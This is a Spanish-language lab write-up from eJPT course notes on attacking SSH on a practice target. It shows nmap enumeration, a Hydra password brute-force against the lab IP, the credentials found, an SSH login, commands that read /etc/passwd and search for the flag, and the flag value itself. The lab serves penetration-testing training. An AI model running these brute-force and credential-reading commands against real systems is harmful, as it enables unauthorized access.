---
title: "SSH"
aliases:
  - "SSH Unix"
  - "SSH Brute-Force"
course: eJPT
module: "Host & Network Penetration Testing — Linux Attacks"
type: lab
tags:
  - ine/ejpt/linux
  - tipo/lab
lang: es
---

# 🔬 SSH

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques basados en host](../../1-system-attack.md) / **SSH**

## Lab 1

> [!example] 🔬 [SSH Login](https://attackdefense.com/challengedetails?cid=1526)
> - IP objetivo: `192.63.218.3`
> - Ataque de **fuerza bruta** (*brute-force*) contra un servidor [OpenSSH](https://www.openssh.com/)
> - La **enumeración y los scripts de Nmap** ya se cubrieron en el [laboratorio de enumeración SSH](../../../assessment-methodologies/3-enumeration/ssh-enum.md)

### Enumeración

```bash
ip -br -c a

nmap -sV 192.63.218.3
```

```bash
22/tcp open  ssh  OpenSSH 7.9p1 Ubuntu 10 (Ubuntu Linux; protocol 2.0)
```

> [!note] Hallazgo
> OpenSSH 7.9p1 no puede explotarse directamente.

### Fuerza bruta (Brute-Force)

- Se puede utilizar el módulo `ssh_login` de Metasploit o la herramienta `Hydra` para realizar fuerza bruta sobre la contraseña de SSH:

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-framework/data/wordlists/common_passwords.txt 192.63.218.3 -t 4 ssh
```

```bash
[22][ssh] host: 192.63.218.3   login: sysadmin   password: hailey
[STATUS] 77.00 tries/min, 77 tries in 00:01h, 273 to do in 00:04h, 4 active
[22][ssh] host: 192.63.218.3   login: rooty   password: pineapple
[...]
```

- Inicia sesión en el objetivo mediante SSH:

```bash
ssh sysadmin@192.63.218.3
```

```bash
groups sysadmin
cat /etc/*release
uname -r
cat /etc/passwd
find / -name "flag"
cat /flag
```

> [!success]- Revelar Flag 🚩
> `eb09cc6f1cd72756da145892892fbf5a`
>
> ![Captura de la flag](assets/image-20230319165718497.png)

------
